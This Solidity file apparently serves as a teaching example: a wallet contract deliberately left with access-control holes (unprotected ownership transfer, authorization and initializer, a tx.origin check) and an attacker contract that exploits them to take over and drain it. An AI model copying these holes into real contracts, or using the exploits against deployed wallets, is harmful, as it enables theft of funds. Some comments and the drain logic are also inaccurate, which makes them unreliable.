// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/**
 * @title Vulnerable Access Control Contract
 * @notice This contract is INTENTIONALLY VULNERABLE to access control issues
 * @dev DO NOT USE IN PRODUCTION
 * 
 * Vulnerability: Missing or improper access control modifiers allow
 * unauthorized users to call privileged functions.
 */
contract VulnerableWallet {
    address public owner;
    mapping(address => bool) public authorized;
    uint256 public withdrawalLimit = 1 ether;
    
    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);
    event Withdrawal(address indexed to, uint256 amount);
    event AuthorizationChanged(address indexed user, bool status);
    
    constructor() {
        owner = msg.sender;
        authorized[msg.sender] = true;
    }
    
    /// @notice Deposit ETH into the wallet
    function deposit() external payable {}
    
    /// @notice VULNERABLE: Missing access control - anyone can transfer ownership!
    function transferOwnership(address newOwner) external {
        // VULNERABILITY: No require(msg.sender == owner)
        address previousOwner = owner;
        owner = newOwner;
        emit OwnershipTransferred(previousOwner, newOwner);
    }
    
    /// @notice VULNERABLE: Missing access control - anyone can authorize addresses!
    function setAuthorization(address user, bool status) external {
        // VULNERABILITY: No access control check
        authorized[user] = status;
        emit AuthorizationChanged(user, status);
    }
    
    /// @notice VULNERABLE: Weak access control - uses tx.origin instead of msg.sender
    function setWithdrawalLimit(uint256 newLimit) external {
        // VULNERABILITY: Using tx.origin instead of msg.sender
        require(tx.origin == owner, "Not owner");
        withdrawalLimit = newLimit;
    }
    
    /// @notice VULNERABLE: Logic error in access control
    function withdraw(uint256 amount) external {
        // VULNERABILITY: Using OR instead of AND - either condition passes!
        require(msg.sender == owner || authorized[msg.sender], "Not authorized");
        require(amount <= withdrawalLimit, "Exceeds limit");
        
        (bool success, ) = msg.sender.call{value: amount}("");
        require(success, "Transfer failed");
        
        emit Withdrawal(msg.sender, amount);
    }
    
    /// @notice VULNERABLE: Unprotected initialization function
    function initialize(address _owner) external {
        // VULNERABILITY: Can be called multiple times to reset owner
        owner = _owner;
        authorized[_owner] = true;
    }
    
    /// @notice Get contract balance
    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}

/**
 * @title Access Control Attacker
 * @notice Demonstrates exploiting access control vulnerabilities
 */
contract AccessControlAttacker {
    VulnerableWallet public vulnerableWallet;
    
    constructor(address _vulnerableWallet) {
        vulnerableWallet = VulnerableWallet(_vulnerableWallet);
    }
    
    /// @notice Exploit: Take over ownership
    function exploitOwnership() external {
        vulnerableWallet.transferOwnership(address(this));
    }
    
    /// @notice Exploit: Authorize self
    function exploitAuthorization() external {
        vulnerableWallet.setAuthorization(address(this), true);
    }
    
    /// @notice Exploit: Re-initialize contract
    function exploitInitialize() external {
        vulnerableWallet.initialize(address(this));
    }
    
    /// @notice Drain funds after gaining access
    function drainFunds() external {
        uint256 balance = vulnerableWallet.getBalance();
        vulnerableWallet.withdraw(balance);
    }
    
    receive() external payable {}
}